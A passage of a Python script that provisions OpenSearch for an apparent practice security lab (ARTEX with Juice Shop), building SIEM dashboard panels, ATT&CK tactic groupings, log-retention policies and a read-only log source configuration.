                {"calculate": "isArray(datum.rule_match.tags) && datum.rule_match.tags.length ? datum.rule_match.tags[0] : 'informational'", "as": "level"},
                {"calculate": "toDate(datum._source.timestamp)", "as": "time"},
                {"calculate": "datetime(year(datum.time), month(datum.time), date(datum.time), hours(datum.time))", "as": "hour"},
            ],
            "config": {"view": {"stroke": None}, "axis": {"labelFontSize": 11, "titleFontSize": 11, "labelLimit": 260},
                       "legend": {"orient": "bottom", "title": None, "labelFontSize": 11}},
            **layers,
        }
        return vis(name, title, "vega", {"spec": json.dumps(spec, ensure_ascii=False, indent=1)}, [])

    level_color = {"field": "level", "type": "nominal", "sort": LEVELS,
                   "scale": {"domain": LEVELS, "range": [LEVEL_COLORS[level] for level in LEVELS]}}
    # The same rules applied to the logs, coloured by level like the findings charts.
    keys = [level + "|" + re.sub(r"[^0-9A-Za-z가-힣 _()/·-]", " ", title) for title, level, _ in rules]
    rule_matches = {
        "$schema": "https://vega.github.io/schema/vega-lite/v5.json",
        "data": {"url": {"%context%": True, "%timefield%": "@timestamp", "index": "practice-juice-shop-*", "body": {"size": 0, "aggs": {
            "rules": {"filters": {"filters": {key: {"query_string": {"query": query, "analyze_wildcard": True}}
                                              for key, (_, _, query) in zip(keys, rules)}}}}}},
            "format": {"property": "aggregations.rules.buckets"}},
        "transform": [
            {"fold": keys, "as": ["key", "bucket"]},
            {"calculate": "split(datum.key, '|')[1]", "as": "rule"},
            {"calculate": "split(datum.key, '|')[0]", "as": "level"},
            {"calculate": "datum.bucket.doc_count", "as": "requests"}],
        "mark": {"type": "bar", "tooltip": True},
        "encoding": {"y": {"field": "rule", "type": "nominal", "sort": "-x", "title": None},
                     "x": {"field": "requests", "type": "quantitative", "title": "요청 수"},
                     "color": level_color},
        "config": {"view": {"stroke": None}, "axis": {"labelFontSize": 11, "titleFontSize": 11, "labelLimit": 260},
                   "legend": {"orient": "bottom", "title": None, "labelFontSize": 11}}}
    table = {"perPage": 10, "showPartialRows": False, "showMetricsAtAllLevels": False,
             "sort": {"columnIndex": 1, "direction": "desc"}, "showTotal": False, "totalFunc": "sum", "percentageCol": ""}
    pie = {"type": "pie", "addTooltip": True, "addLegend": True, "legendPosition": "bottom", "isDonut": True,
           "labels": {"show": False, "values": True, "last_level": True, "truncate": 100}}
    heatmap = {"type": "heatmap", "addTooltip": True, "addLegend": True, "enableHover": False, "legendPosition": "bottom", "times": [],
               "colorsNumber": 5, "colorSchema": "Blues", "setColorRange": False, "colorsRange": [], "invertColors": False,
               "percentageMode": False, "valueAxes": [{"show": False, "id": "ValueAxis-1", "type": "value",
                                                       "scale": {"type": "linear", "defaultYExtents": False},
                                                       "labels": {"show": False, "rotate": 0, "overwriteColor": False, "color": "black"}}]}
    status_filters = filters([
        kql("status >= 200 and status < 300", "2xx"), kql("status >= 300 and status < 400", "3xx"),
        kql("status >= 400 and status < 500", "4xx"), kql("status >= 500", "5xx"), kql("not status:*", "응답 없음")])
    login = 'event_kind:audit and path:"/rest/user/login"'
    alarm = [(0, 1), (1, 20), (20, 100000000)]

    # MITRE ATT&CK: 규칙을 전술로 묶고, 각 전술의 조건을 OR 로 합친다(기법 번호는 라벨에).
    tactic_group = {}
    for title, _, query in rules:
        mapped = attack.get(title)
        if not mapped:
            continue
        tactic, technique = mapped
        bucket = tactic_group.setdefault(tactic, {"queries": [], "tech": set()})
        bucket["queries"].append(query)
        if technique:
            bucket["tech"].add(technique)
    ordered_tactics = [t for t in ATTACK_ORDER if t in tactic_group] + [t for t in tactic_group if t not in ATTACK_ORDER]
    tactic_palette = ["#BD271E", "#E7664C", "#DA8B45", "#D6BF57", "#6092C0", "#54B399", "#9170B8", "#98A2B3"]
    tactic_items, tactic_colors = [], {}
    for i, tactic in enumerate(ordered_tactics):
        bucket = tactic_group[tactic]
        label = ATTACK_TACTICS.get(tactic, tactic)
        if bucket["tech"]:
            label += " (" + ", ".join(sorted(bucket["tech"])) + ")"
        tactic_items.append({"input": {"query": " OR ".join(f"({q})" for q in bucket["queries"]), "language": "lucene"}, "label": label})
        tactic_colors[label] = tactic_palette[i % len(tactic_palette)]

    def search(name, title, query, language, columns):
        return {"type": "search", "id": f"artex-siem-{name}", "references": index_ref, "attributes": {
            "title": title, "description": "", "hits": 0, "version": 1, "columns": columns, "sort": [["@timestamp", "desc"]],
            "kibanaSavedObjectMeta": {"searchSourceJSON": json.dumps({
                "query": {"query": query, "language": language}, "filter": [], "highlightAll": True, "version": True,
                "indexRefName": "kibanaSavedObjectMeta.searchSourceJSON.index"})}}}

    request_columns = ["method", "path", "status", "action", "source_ip", "user_agent", "artex_verification_id"]
    # 의심 요청은 규칙이 본 값(쿼리 문자열, 로그인 email 같은 본문 필드)도 보여 준다. 조건에 맞은 부분이 강조된다.
    suspicious_columns = ["method", "path", "query", "body_fields", "status", "source_ip", "user_agent"]
    rows = [  # each row: (height, [(object, width, show panel title)])
        (8, [(text("header", SIEM_HEADER), 48, False)]),
        (6, [(tile("requests", "전체 요청", count(), (audit, "kuery")), 8, False),
             (tile("suspicious", "의심 요청", count(), (suspicious, "lucene"), alarm), 8, False),
             (tile("errors", "오류 응답 (4xx·5xx)", count(), ("event_kind:audit and status >= 400", "kuery"), alarm), 8, False),
             (tile("sources", "출발지 IP 수", metric_agg("1", "cardinality", "source_ip", ""), (audit, "kuery")), 8, False),
             (tile("runs", "진단 실행 수", metric_agg("1", "cardinality", "artex_verification_id", ""), (audit, "kuery")), 8, False),
             (tile("proxy-alerts", "프록시 경보", count(), ("event_kind:alert", "kuery"), alarm), 8, False)]),

        (5, [(section("detection", "탐지", f"위 줄은 탐지기가 실제로 남긴 탐지 결과, 아래 줄은 같은 규칙의 검색식을 로그에 적용한 요청 수입니다."), 48, False)]),
        (13, [(findings("findings-time", "탐지 결과 추이 (수준별, 1시간 단위)", {
                  "mark": {"type": "bar", "tooltip": True, "width": 14},
                  "encoding": {"x": {"field": "hour", "type": "temporal", "title": None, "axis": {"format": "%m-%d %H:%M", "labelAngle": 0, "tickCount": 6}},
                               "y": {"aggregate": "count", "type": "quantitative", "title": "탐지 결과 수"},
                               "color": level_color}}), 22, True),
              (findings("findings-rules", "규칙별 탐지 결과", {
                  "mark": {"type": "bar", "tooltip": True},
                  "encoding": {"y": {"field": "rule", "type": "nominal", "sort": "-x", "title": None},
                               "x": {"aggregate": "count", "type": "quantitative", "title": "탐지 결과 수"},
                               "color": level_color}}), 16, True),
              (findings("findings-levels", "수준별 탐지 결과", {
                  "mark": {"type": "arc", "innerRadius": 45, "tooltip": True},
                  "encoding": {"theta": {"aggregate": "count", "type": "quantitative", "title": "탐지 결과 수"},
                               "color": level_color}}), 10, True)]),
        (12, [(vis("rules-time", "시간대별 규칙 조건 일치 요청", "histogram", chart(),
                   [count(), over_time(), filters(rule_filters)], query=suspicious, language="lucene", colors=rule_colors), 28, True),
              (vis("rules", "규칙별 조건 일치 요청", "vega", {"spec": json.dumps(rule_matches, ensure_ascii=False, indent=1)}, []), 20, True)]),

        (5, [(section("attack", "MITRE ATT&CK", "탐지 규칙에 붙은 ATT&CK 전술·기법으로 조건 일치 요청을 분류합니다. 괄호 안은 규칙의 attack.tXXXX 기법 번호입니다."), 48, False)]),
        (12, [(vis("attack-time", "전술별 조건 일치 요청 추이", "histogram", chart(),
                   [count(), over_time(), filters(tactic_items)], query=suspicious, language="lucene", colors=tactic_colors), 28, True),
              (vis("attack-table", "전술·기법별 요청", "table", table,
                   [count(), filters(tactic_items, schema="bucket", agg_id="2")], query=suspicious, language="lucene"), 20, True)]),

        (5, [(section("traffic", "트래픽", "감사 프록시를 지난 모든 요청입니다."), 48, False)]),
        (12, [(vis("requests", "시간대별 요청 (응답 상태)", "area", chart("area", series="area"),
                   [count(), over_time(), status_filters], colors=STATUS_COLORS), 28, True),
              (vis("status", "응답 상태 코드", "pie", pie, [count(), terms("status", "상태 코드", schema="segment")]), 10, True),
              (vis("methods", "요청 메서드", "pie", pie, [count(), terms("method", "메서드", schema="segment")]), 10, True)]),
        (14, [(vis("path-heatmap", "경로별 요청 히트맵", "heatmap", heatmap,
                   [count(), over_time(), terms("path", "경로", size=12, schema="group", agg_id="3")]), 24, True),
              (vis("top-paths", "요청 경로 상위", "table", table,
                   [count(), metric_agg("3", "cardinality", "source_ip", "출발지 IP 수"), metric_agg("4", "max", "@timestamp", "마지막 요청"),
                    terms("path", "경로", size=20)]), 24, True)]),

        (5, [(section("sources", "출발지·클라이언트", "출발지 IP는 프록시가 본 TCP 상대 주소입니다. 이 필드를 기록하기 전의 요청은 포함되지 않습니다."), 48, False)]),
        (13, [(vis("source-table", "출발지 IP 상위", "table", table,
                   [count(), metric_agg("3", "cardinality", "path", "경로 수"), metric_agg("4", "max", "@timestamp", "마지막 요청"),
                    terms("source_ip", "출발지 IP")]), 16, True),
              (vis("source-time", "출발지 IP별 요청 추이", "histogram", chart(),
                   [count(), over_time(), terms("source_ip", "출발지 IP", size=5, schema="group", agg_id="3")]), 16, True),
              (vis("agent-table", "User-Agent 상위", "table", table,
                   [count(), metric_agg("3", "cardinality", "source_ip", "출발지 IP 수"), terms("user_agent", "User-Agent")]), 16, True)]),

        (5, [(section("geo", "지역·출처", "실제 실습 트래픽은 내부(사설) IP라 위치가 나오지 않습니다. 이 구역은 공개 IP와 위치를 넣은 **샘플 데이터**(`practice-sample-web`, sample=true)로 공격이 어느 지역에서 들어오는지 보여 줍니다."), 48, False)]),
        (12, [(tile("geo-countries", "출발지 국가 수", metric_agg("1", "cardinality", "geo.country_iso", ""), ("event_kind:audit", "kuery"), ref=sample_ref), 8, False),
              (vis("geo-top", "출발지 국가 상위 (요청 수)", "histogram", chart(horizontal=True, legend=False),
                   [count(), terms("geo.country_name", "국가", size=12, schema="segment")], query=audit, ref=sample_ref), 20, True),
              (vis("geo-time", "국가별 요청 추이", "area", chart("area", series="area"),
                   [count(), over_time(), terms("geo.country_name", "국가", size=6, schema="group", agg_id="3")], query=audit, ref=sample_ref), 20, True)]),
        (13, [(vis("geo-table", "국가·출발지", "table", table,
                   [count(), metric_agg("3", "cardinality", "source_ip", "출발지 IP 수"), metric_agg("4", "cardinality", "path", "경로 수"),
                    metric_agg("5", "max", "@timestamp", "마지막 요청"), terms("geo.country_name", "국가", size=20)], query=audit, ref=sample_ref), 24, True),
              (vis("geo-logins", "국가별 로그인 실패 (401)", "table", table,
                   [count("실패 수"), metric_agg("3", "cardinality", "source_ip", "출발지 IP 수"), metric_agg("4", "max", "@timestamp", "마지막 실패"),
                    terms("geo.country_name", "국가")], query='event_kind:audit and path:"/rest/user/login" and status:401', ref=sample_ref), 24, True)]),

        (5, [(section("auth", "인증", "`/rest/user/login` 요청입니다. 같은 출발지의 실패가 반복되면 무차별 대입 시도를 의심할 수 있습니다."), 48, False)]),
        (12, [(vis("login-time", "로그인 시도 결과 추이", "histogram", chart(),
                   [count("시도 수"), over_time(), filters([kql("status:200", "성공 (200)"), kql("status:401", "실패 (401)"),
                                                          kql("not status:200 and not status:401", "기타")])],
                   query=login, colors={"성공 (200)": "#54B399", "실패 (401)": "#E7664C", "기타": "#98A2B3"}), 28, True),
              (vis("login-failures", "로그인 실패 출발지 상위", "table", table,
                   [count("실패 수"), metric_agg("3", "min", "@timestamp", "첫 실패"), metric_agg("4", "max", "@timestamp", "마지막 실패"),
                    terms("source_ip", "출발지 IP")], query=login + " and status:401"), 20, True)]),

        (5, [(section("artex", "ARTEX 진단 실행", "실행 UUID 헤더(`X-ARTEX-Verification-ID`)가 붙은 요청입니다. 진단 실행 검증이 근거로 삼는 로그입니다."), 48, False)]),
        (12, [(vis("verification-time", "진단 요청과 그 밖의 요청", "histogram", chart(),
                   [count(), over_time(), filters([kql("artex_verification_id:*", "ARTEX 진단 요청"), kql("not artex_verification_id:*", "그 밖의 요청")])],
                   colors={"ARTEX 진단 요청": "#9170B8", "그 밖의 요청": "#D3DAE6"}), 20, True),
              (vis("verification", "진단 실행별 요청", "table", table,
                   [count(), metric_agg("3", "cardinality", "path", "경로 수"), metric_agg("4", "min", "@timestamp", "첫 요청"),
                    metric_agg("5", "max", "@timestamp", "마지막 요청"), terms("artex_verification_id", "검증 ID (실행 UUID)", size=20)],
                   query="event_kind:audit and artex_verification_id:*"), 28, True)]),

        (5, [(section("events", "최근 이벤트", "행을 펼치면 원본 로그 전체를 볼 수 있습니다."), 48, False)]),
        (16, [(search("suspicious", "최근 의심 요청 (탐지 규칙 조건 일치)", suspicious, "lucene", suspicious_columns), 48, True)]),
        (14, [(search("proxy-alerts", "최근 프록시 경보", "event_kind:alert", "kuery", ["rule_id", "severity", "path", "status", "source_ip", "message"]), 24, True),
              (search("errors", "최근 오류 응답 (4xx·5xx)", "event_kind:audit and status >= 400", "kuery", ["method", "path", "status", "source_ip", "user_agent"]), 24, True)]),
    ]
    saved, layout, references, y = [], [], [], 0
    for height, row in rows:
        x = 0
        for item, width, titled in row:
            position = len(saved)
            saved.append(item)
            layout.append({"version": "2.19.0", "gridData": {"x": x, "y": y, "w": width, "h": height, "i": str(position)},
                           "panelIndex": str(position), "embeddableConfig": {} if titled else {"hidePanelTitles": True},
                           "panelRefName": f"panel_{position}"})
            references.append({"name": f"panel_{position}", "type": item["type"], "id": item["id"]})
            x += width
        y += height
    board = {"type": "dashboard", "id": SIEM_DASHBOARD, "references": references, "attributes": {
        "title": "ARTEX 실습 SIEM 개요", "description": "감사 프록시 요청 로그와 Security Analytics 탐지 결과", "hits": 0, "version": 1,
        "panelsJSON": json.dumps(layout), "optionsJSON": json.dumps({"hidePanelTitles": False, "useMargins": True}),
        "timeRestore": True, "timeFrom": "now-24h", "timeTo": "now", "refreshInterval": {"pause": False, "value": 60000},
        "kibanaSavedObjectMeta": {"searchSourceJSON": no_index}}}
    return saved + [board]


def dashboards(host, port, password, rules):
    """Index patterns for Discover and the SIEM overview; reapplied on every run (overwrite)."""
    auth = "Basic " + base64.b64encode(f"admin:{password}".encode()).decode()

    def call(method, path, body=None, ok=(200, 201)):
        conn = http.client.HTTPConnection(host, port, timeout=60)
        try:
            conn.request(method, path, body=None if body is None else json.dumps(body, ensure_ascii=False).encode("utf-8"), headers={
                "Authorization": auth, "Content-Type": "application/json", "osd-xsrf": "true"})
            res = conn.getresponse()
            raw = res.read()
        finally:
            conn.close()
        if res.status not in ok:
            sys.exit(f"Dashboards {method} {path} 실패: HTTP {res.status} {raw[:400].decode(errors='replace')}")
        return json.loads(raw) if raw else {}

    for object_id, title in INDEX_PATTERNS:
        call("POST", f"/api/saved_objects/index-pattern/{object_id}?overwrite=true",
             {"attributes": {"title": title, "timeFieldName": "@timestamp"}})
    call("POST", "/api/opensearch-dashboards/settings", {"changes": {"defaultIndex": INDEX_PATTERNS[0][0]}})
    print("Dashboards 인덱스 패턴: " + ", ".join(title for _, title in INDEX_PATTERNS))
    objects = siem_objects(INDEX_PATTERNS[0][0], INDEX_PATTERNS[1][0], rules, rule_attack_tags())
    out = call("POST", "/api/saved_objects/_bulk_create?overwrite=true", objects)
    failed = [f"{o.get('type')}/{o.get('id')}: {o['error'].get('message')}" for o in out.get("saved_objects", []) if o.get("error")]
    if failed:
        sys.exit("Dashboards SIEM 대시보드 저장 실패: " + "; ".join(failed)[:600])
    for kind, object_id in SIEM_RETIRED:
        call("DELETE", f"/api/saved_objects/{kind}/{object_id}", ok=(200, 404))
    print(f"Dashboards SIEM 대시보드 (패널 {len(objects) - 1}개): http://127.0.0.1:{port}/app/dashboards#/view/{SIEM_DASHBOARD}")


def retention_days():
    raw = os.environ.get("ARTEX_PRACTICE_OS_RETENTION_DAYS", "").strip() or str(RETENTION_DEFAULT_DAYS)
    if not raw.isdigit() or not 1 <= int(raw) <= 3650:
        sys.exit("ARTEX_PRACTICE_OS_RETENTION_DAYS 는 1 에서 3650 사이의 숫자여야 합니다.")
    return int(raw)


def ism_policy(node, policy_id, policy):
    path = f"/_plugins/_ism/policies/{policy_id}"
    status, current = node.call("GET", path, ok=(200, 404))
    if status == 200:
        path += f"?if_seq_no={current['_seq_no']}&if_primary_term={current['_primary_term']}"
    node.call("PUT", path, policy)


def ism_attach(node, policy_id, names):
    """Attach a policy to indexes that exist, and move ones on an earlier version of it."""
    # A few dozen names at a time keep the request line under OpenSearch's limit.
    for i in range(0, len(names), 40):
        batch = ",".join(names[i:i + 40])
        node.call("POST", f"/_plugins/_ism/add/{batch}", {"policy_id": policy_id})
        node.call("POST", f"/_plugins/_ism/change_policy/{batch}", {"policy_id": policy_id})


def rollover_policy(alias, every, days):
    return {"policy": {
        "description": f"ARTEX 요청 로그({alias}): {every}일마다 새 쓰기 인덱스로 넘기고 {days}일 뒤에 지운다",
        "default_state": "hot",
        "states": [
            {"name": "hot", "actions": [{"rollover": {"min_index_age": f"{every}d"}}],
             "transitions": [{"state_name": "delete", "conditions": {"min_index_age": f"{days}d"}}]},
            {"name": "delete", "actions": [{"delete": {}}], "transitions": []},
        ],
        # Above the retention policy, whose pattern these names also match.
        "ism_template": [{"index_patterns": [f"{alias}-2*-0*"], "priority": 200}],
    }}


def retention(node, days):
    """Index State Management: a new write index for the request logs each day and for the
    web server logs each week, and log indexes deleted once they are older than `days`."""
    rollovers = {LIVE_ALIAS: ROLLOVER_POLICY, WEB_ALIAS: WEB_ROLLOVER_POLICY}
    ism_policy(node, ROLLOVER_POLICY, rollover_policy(LIVE_ALIAS, 1, days))
    ism_policy(node, WEB_ROLLOVER_POLICY, rollover_policy(WEB_ALIAS, min(WEB_ROLLOVER_DAYS, days), days))
    policy = {"policy": {
        "description": f"ARTEX 실습 로그와 OpenSearch 감사 로그를 {days}일 뒤에 지운다",
        "default_state": "keep",
        "states": [
            {"name": "keep", "actions": [],
             "transitions": [{"state_name": "delete", "conditions": {"min_index_age": f"{days}d"}}]},
            {"name": "delete", "actions": [{"delete": {}}], "transitions": []},
        ],
        # New indexes pick the policy up from here when they are created.
        "ism_template": [{"index_patterns": RETENTION_PATTERNS, "priority": 100}],
    }}
    ism_policy(node, RETENTION_POLICY, policy)
    _, found = node.call("GET", "/_resolve/index/" + ",".join(RETENTION_PATTERNS))
    names = sorted(index["name"] for index in found.get("indices", []))
    for alias, rollover in rollovers.items():
        ism_attach(node, rollover, [name for name in names if LIVE_ROLLOVER.match(name) and name.startswith(alias)])
    ism_attach(node, RETENTION_POLICY, [name for name in names if not LIVE_ROLLOVER.match(name)])


def log_source(pin, reader_password):
    """What opensearch-start.sh hands to `artex logs connect`: the live request logs, read with
    the read-only account, and other web servers' logs. The samples are left out, so what shows up
    is what really happened."""
    return {
        "name": "실습 OpenSearch",
        "enabled": True,
        "username": READER_USER,
        "password": reader_password,
        "config": {
            "type": "opensearch",
            "base_url": "https://practice-opensearch:9200",
            "tls_fingerprint": pin,
            "timestamp_field": "@timestamp",
            "sourcetype_field": "event.dataset",
            "correlation_field": "artex_verification_id",
            "action_field": "action",
            "streams": [
                {"index": "practice-juice-shop-*", "kind": "audit", "sourcetype": "juice_shop.audit"},
                {"index": "practice-juice-shop-*", "kind": "alert", "findings": LOG_TYPE},
                {"index": f"{WEB_ALIAS}-*", "kind": "audit", "sourcetype": WEB_DATASET},
                {"index": f"{WEB_ALIAS}-*", "kind": "alert", "findings": LOG_TYPE},
            ],
        },
    }


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--secrets", type=Path)
    # stack-smoke.sh 가 샘플 인덱스 문서 수를 숫자로 박아 두지 않고 여기서 받아 쓴다.
    # 샘플을 고쳐도 기대값이 따라오므로 둘이 어긋나지 않는다. 클러스터에 붙지 않는다.
    p.add_argument("--sample-count", action="store_true", help="샘플 문서 수만 출력하고 끝낸다")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", default=9201, type=int)
    p.add_argument("--dashboards-port", default=5602, type=int)
    p.add_argument("--step", choices=("cluster", "dashboards", "health", "ready", "shipping", "source"), default="cluster")
    p.add_argument("--logs", type=Path, help="감사 프록시의 로그 폴더 (--step shipping)")
    p.add_argument("--rules-file", type=Path, help="앱이 읽을 탐지 규칙 파일 (--step cluster)")
    a = p.parse_args()
    if a.sample_count:
        print(sum(1 for _ in sample_events(datetime.now(timezone.utc))))
        return
    if a.secrets is None:
        p.error("--secrets 가 필요합니다.")
    env = env_file(a.secrets / "compose.env")
    admin = Node(a.host, a.port, a.secrets / "tls", "admin", env["PRACTICE_OS_ADMIN_PASSWORD"])
    pin = admin.pin
    if a.step == "source":
        print(json.dumps(log_source(pin, (a.secrets / "reader.password").read_text().strip()), ensure_ascii=False))
        return
    if a.step in ("health", "ready", "shipping"):
        # For local-status.sh: one line, and a failing exit when there is something to fix.
        admin.timeout = 10
        if a.step in ("health", "ready"):
            # "ready" is for local-restore.sh: the container reports healthy as soon as it
            # answers, while the data is still being read back in. Yellow means every
            # primary shard is in place, so the data can be searched.
            status, unassigned = health(admin)
            print(f"{status} (배정되지 않은 샤드 {unassigned}개)")
            sys.exit(0 if status in (("green",) if a.step == "health" else ("green", "yellow")) else 1)
        if a.logs is None:
            p.error("--step shipping 에는 --logs 가 필요합니다.")
        fine, line = shipping(admin, a.logs)
        print(line)
        sys.exit(0 if fine else 1)
    if a.step == "dashboards":
        dashboards(a.host, a.dashboards_port, env["PRACTICE_OS_ADMIN_PASSWORD"], detection_queries(admin))
        return
    reader_password = (a.secrets / "reader.password").read_text().strip()
    accounts(admin, env["PRACTICE_OS_DASHBOARDS_PASSWORD"])
    security(admin, reader_password, env["PRACTICE_OS_WRITER_PASSWORD"])
    # The policies first: the request log write index that templates() makes picks
    # its policy (rollover) up when it is created.
    days = retention_days()
    retention(admin, days)
    renew = templates(admin)
    samples = reseed(admin)
    rules = siem(admin, renew)
    if a.rules_file:
        write_rules_file(a.rules_file, current_rules(admin))
    single_node(admin)

    reader = admin.as_user(READER_USER, reader_password)
    _, who = reader.call("GET", "/_plugins/_security/authinfo")
    _, count = reader.call("GET", f"/{SAMPLE_INDEX}/_count")
    _, live = reader.call("GET", "/practice-juice-shop-*/_count")
    _, web = reader.call("GET", f"/{WEB_ALIAS}-*/_count")
    _, findings = reader.call("GET", f"/_plugins/_security_analytics/findings/_search?detectorType={LOG_TYPE}&size=1")
    if who.get("user_name") != READER_USER or count.get("count") != samples or "total_findings" not in findings:
        sys.exit("조회 전용 계정 확인에 실패했습니다.")

    fingerprint = ":".join(pin[i:i + 2] for i in range(0, len(pin), 2)).upper()
    info = f"""ARTEX 로그 연결 → 연결 종류: OpenSearch
  주소            https://practice-opensearch:9200
  인증서 SHA-256  {fingerprint}
  계정            {READER_USER}
  비밀번호        cat {a.secrets / 'reader.password'}
  시각 필드       @timestamp (기본값)
  데이터셋 필드   event.dataset (기본값)
  로그 스트림 (인덱스 · 데이터셋 · 종류)
    {SAMPLE_INDEX}     practice.sample.audit  감사   샘플 {samples}건 (sample=true)
    {SAMPLE_INDEX}     practice.sample.alert  경보
    practice-juice-shop-*   juice_shop.audit       감사   감사 프록시 실제 로그 {live.get('count', 0)}건
    practice-juice-shop-*   juice_shop.alert       경보
    {WEB_ALIAS}-*     {WEB_DATASET}             감사   다른 웹 서버 접속 로그 {web.get('count', 0)}건
  탐지 (Security Analytics)
    로그 유형 {LOG_TYPE} · 탐지기 {', '.join(hit['_source']['name'] for hit in practice_detectors(admin)[0])} · 규칙 {rules}개 · 탐지 결과 {findings.get('total_findings', 0)}건
    ARTEX 경보 스트림: 인덱스 practice-juice-shop-* · 종류 경보 · 탐지 로그 유형 {LOG_TYPE}
                       인덱스 {WEB_ALIAS}-* · 종류 경보 · 탐지 로그 유형 {LOG_TYPE}
  보존            실제 로그는 별칭 {LIVE_ALIAS} 로 쓰고 하루마다 새 인덱스로 넘깁니다.
                  웹 서버 로그는 별칭 {WEB_ALIAS} 로 쓰고 {WEB_ROLLOVER_DAYS}일마다 넘깁니다.
                  로그 인덱스와 OpenSearch 감사 로그는 {days}일 뒤에 지워집니다
  조사 예시      대상 {TARGET}, 경로 /ftp, 최근 3시간
"""
    (a.secrets / "connection.txt").write_text(info)
    print(info, end="")


if __name__ == "__main__":
    main()
